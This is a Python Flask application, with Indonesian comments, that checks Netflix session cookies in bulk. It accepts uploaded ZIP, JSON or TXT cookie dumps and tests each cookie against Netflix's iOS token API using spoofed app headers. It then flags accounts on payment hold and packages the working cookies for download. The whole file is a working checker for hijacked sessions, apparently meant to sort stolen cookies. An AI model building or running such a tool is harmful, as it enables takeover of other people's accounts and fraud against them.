import io
import json
import os
import urllib.parse
import zipfile
from concurrent.futures import ThreadPoolExecutor, as_completed

from flask import Flask, request, render_template, jsonify, send_file
import requests
from requests.exceptions import RequestException

app = Flask(__name__)

# --- Batas keamanan ---
MAX_ZIP_SIZE_BYTES = 10 * 1024 * 1024
MAX_FILE_SIZE_BYTES = 5 * 1024 * 1024
MAX_TOTAL_UNCOMPRESSED_BYTES = 50 * 1024 * 1024
MAX_FILES_IN_ZIP = 100
MAX_CONCURRENT_WORKERS = 3

# --- Konstanta API Netflix ---
NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

NFTOKEN_BASE_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Jakarta",
}

# --- Konstanta Web Netflix ---
WEB_CHECK_URL = "https://www.netflix.com/browse"
WEB_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
}


def parse_cookie_content(content: str) -> dict:
    """Mem-parsing konten cookie (JSON array, Netscape, atau string mentah)."""
    content = content.strip()
    cookies = {}

    def clean_text(text):
        if not isinstance(text, str):
            return text
        return text.encode("ascii", "ignore").decode("ascii")

    # 1. JSON (array objek)
    try:
        data = json.loads(content)
        if isinstance(data, list):
            for cookie in data:
                name = cookie.get("name")
                value = cookie.get("value")
                if name and value is not None:
                    cookies[clean_text(name)] = clean_text(value)
            if cookies:
                return cookies
    except json.JSONDecodeError:
        pass

    # 2. Netscape
    for line in content.splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            cookies[clean_text(parts[5])] = clean_text(parts[6])
    if cookies:
        return cookies

    # 3. String mentah "key=value; key2=value2"
    for pair in content.split(";"):
        if "=" in pair:
            key, value = pair.split("=", 1)
            cookies[clean_text(key.strip())] = clean_text(value.strip())

    return cookies


def check_cookie_validity(cookies: dict) -> tuple[bool, str]:
    """Verifikasi Ganda: API Mobile & Web (deteksi Hold Pay)."""
    netflix_id = cookies.get("NetflixId")
    secure_netflix_id = cookies.get("SecureNetflixId")
    
    if not netflix_id or not secure_netflix_id:
        return False, "Cookie tidak lengkap"

    def safe_str(s):
        if not isinstance(s, str):
            s = str(s)
        return s.encode('latin-1', 'ignore').decode('latin-1')

    # LANGKAH 1: Verifikasi API Mobile
    session_mobile = requests.Session()
    safe_nid = safe_str(urllib.parse.unquote(netflix_id))
    safe_snid = safe_str(urllib.parse.unquote(secure_netflix_id))
    
    session_mobile.cookies.set("NetflixId", safe_nid, domain=".netflix.com")
    session_mobile.cookies.set("SecureNetflixId", safe_snid, domain=".netflix.com")
    session_mobile.headers.update(NFTOKEN_BASE_HEADERS)

    try:
        response = session_mobile.get(
            NFTOKEN_API_URL,
            params=NFTOKEN_QUERY_PARAMS,
            timeout=10,
            verify=False,
        )
        if response.status_code != 200:
            return False, "Gagal API (HTTP Error)"
        data = response.json()
        token = (
            (data.get("value") or {})
            .get("account", {})
            .get("token", {})
            .get("default", {})
            .get("token")
        )
        if not token:
            return False, "Gagal generate token (Cookie mati)"
    except (RequestException, json.JSONDecodeError, KeyError):
        return False, "Gagal API (Request Error)"
    finally:
        session_mobile.close()

    # LANGKAH 2: Verifikasi Web & Deteksi Hold Pay
    session_web = requests.Session()
    for k, v in cookies.items():
        safe_v = safe_str(urllib.parse.unquote(v))
        session_web.cookies.set(k, safe_v, domain=".netflix.com")
        
    session_web.headers.update(WEB_HEADERS)

    try:
        web_resp = session_web.get(WEB_CHECK_URL, timeout=10, allow_redirects=True)
        
        if "login" in web_resp.url.lower():
            return False, "Cookie mati (Redirect ke Login)"
            
        html_lower = web_resp.text.lower()
        hold_keywords = [
            "update your payment information",
            "unable to process your last payment",
            "perbarui informasi pembayaran",
            "add a payment method",
            "your account is on hold",
            "akun anda ditangguhkan",
        ]
        
        for keyword in hold_keywords:
            if keyword in html_lower:
                return False, "Hold Pay (Tagihan belum dibayar)"

        if "billing" in web_resp.url.lower() or "yourAccount" in web_resp.url.lower():
            return False, "Hold Pay / Suspend"
             
        if web_resp.status_code == 200:
            return True, "Valid"
            
    except RequestException:
        return False, "Gagal cek Web"
    finally:
        session_web.close()

    return False, "Tidak diketahui"


def process_cookie_content(content: str, filename: str) -> dict:
    """Memproses satu konten cookie dan mengembalikan status validasi."""
    try:
        cookies = parse_cookie_content(content)
        if not cookies:
            return {"filename": filename, "valid": False, "error": "Tidak ada cookie valid."}
        
        if "NetflixId" not in cookies or "SecureNetflixId" not in cookies:
            return {"filename": filename, "valid": False, "error": "Cookie NetflixId/SecureNetflixId tidak lengkap."}

        is_valid, reason = check_cookie_validity(cookies)
        
        if is_valid:
            cookie_string = ";".join(f"{k}={v}" for k, v in cookies.items())
            return {"filename": filename, "valid": True, "cookie_string": cookie_string, "status": reason}
        else:
            return {"filename": filename, "valid": False, "error": reason}
            
    except Exception as e:
        return {"filename": filename, "valid": False, "error": f"Error: {str(e)}"}


def extract_cookie_files_from_zip(zip_bytes: bytes) -> list[tuple[str, str]]:
    """Ekstrak file .txt/.json dari ZIP."""
    try:
        zf = zipfile.ZipFile(io.BytesIO(zip_bytes))
    except zipfile.BadZipFile:
        raise ValueError("File ZIP tidak valid atau rusak.")

    with zf:
        candidates = []
        total_uncompressed = 0

        for info in zf.infolist():
            if info.is_dir():
                continue
            normalized = info.filename.replace("\\", "/")
            base = os.path.basename(normalized)
            if not base or base.startswith(".") or normalized.startswith("__MACOSX/"):
                continue
            if not base.lower().endswith((".txt", ".json")):
                continue

            if info.file_size > MAX_FILE_SIZE_BYTES:
                continue

            total_uncompressed += info.file_size
            if total_uncompressed > MAX_TOTAL_UNCOMPRESSED_BYTES:
                raise ValueError(f"Total ukuran file melebihi batas {MAX_TOTAL_UNCOMPRESSED_BYTES // (1024*1024)} MB.")

            candidates.append(info)

        if not candidates:
            raise ValueError("Tidak ada file .txt atau .json di dalam ZIP.")

        if len(candidates) > MAX_FILES_IN_ZIP:
            raise ValueError(f"Jumlah file ({len(candidates)}) melebihi batas maksimal {MAX_FILES_IN_ZIP}.")

        extracted = []
        for info in candidates:
            try:
                raw = zf.read(info.filename)
                text = raw.decode("utf-8", errors="ignore")
                extracted.append((info.filename, text))
            except Exception:
                extracted.append((info.filename, ""))

        return extracted


def parse_cookies_json_array(content: str) -> list[tuple[str, str]]:
    """Mem-parsing file cookies.json (array of strings) menjadi list (filename, cookie_string)."""
    try:
        data = json.loads(content)
    except json.JSONDecodeError:
        raise ValueError("File JSON tidak valid.")
    
    if not isinstance(data, list):
        raise ValueError("Format cookies.json harus berupa array of strings.")
    
    extracted = []
    for idx, item in enumerate(data):
        if not isinstance(item, str):
            continue  # lewati jika bukan string
        fname = f"cookie_{idx + 1}.txt"
        extracted.append((fname, item))
    
    if not extracted:
        raise ValueError("Tidak ada cookie string valid di dalam array JSON.")
    
    return extracted


# --------------------------- ROUTES ---------------------------

@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        if "cookie_file" not in request.files:
            return jsonify({"error": "Tidak ada file yang diunggah."}), 400

        file = request.files["cookie_file"]
        if not file.filename:
            return jsonify({"error": "Nama file kosong."}), 400

        filename_lower = file.filename.lower()
        file_bytes = file.read()

        # ============ MODE ZIP ============
        if filename_lower.endswith(".zip"):
            if len(file_bytes) > MAX_ZIP_SIZE_BYTES:
                return jsonify({"error": f"File ZIP terlalu besar (maks {MAX_ZIP_SIZE_BYTES // (1024*1024)} MB)."}), 400
            try:
                tasks = extract_cookie_files_from_zip(file_bytes)
            except ValueError as e:
                return jsonify({"error": str(e)}), 400

        # ============ MODE JSON (Array of Strings) ============
        elif filename_lower.endswith(".json"):
            try:
                content = file_bytes.decode("utf-8", errors="ignore")
                tasks = parse_cookies_json_array(content)
            except ValueError as e:
                return jsonify({"error": str(e)}), 400

        # ============ MODE TXT (Single Cookie) ============
        elif filename_lower.endswith(".txt"):
            try:
                content = file_bytes.decode("utf-8", errors="ignore")
                tasks = [(file.filename, content)]
            except Exception as e:
                return jsonify({"error": f"Gagal membaca file TXT: {str(e)}"}), 400

        else:
            return jsonify({"error": "Format file tidak didukung. Gunakan .zip, .json, atau .txt"}), 400

        # --- Proses paralel untuk semua mode ---
        results = []
        with ThreadPoolExecutor(max_workers=MAX_CONCURRENT_WORKERS) as executor:
            future_map = {
                executor.submit(process_cookie_content, content, fname): fname
                for fname, content in tasks
            }
            for future in as_completed(future_map):
                results.append(future.result())

        results.sort(key=lambda r: r["filename"])

        # Kumpulkan yang valid
        valid_cookie_strings = []
        for r in results:
            if r["valid"] and "cookie_string" in r:
                valid_cookie_strings.append(r["cookie_string"])

        # Simpan ke /tmp
        tmp_path = "/tmp/valid_cookies.json"
        try:
            with open(tmp_path, "w", encoding="utf-8") as f:
                json.dump(valid_cookie_strings, f, indent=2, ensure_ascii=False)
            download_available = True
        except Exception as e:
            download_available = False
            print(f"Gagal menyimpan file sementara: {e}")

        success_count = len(valid_cookie_strings)
        return jsonify({
            "mode": "batch" if filename_lower.endswith(".zip") or filename_lower.endswith(".json") else "single",
            "total": len(results),
            "success": success_count,
            "failed": len(results) - success_count,
            "results": results,
            "download_available": download_available,
            "download_url": "/download-cookies" if download_available else None,
        })

    return render_template("index.html")


@app.route("/download-cookies")
def download_cookies():
    tmp_path = "/tmp/valid_cookies.json"
    if not os.path.exists(tmp_path):
        return jsonify({"error": "File tidak ditemukan. Silakan proses ulang."}), 404
    return send_file(tmp_path, as_attachment=True, download_name="cookies.json", mimetype="application/json")
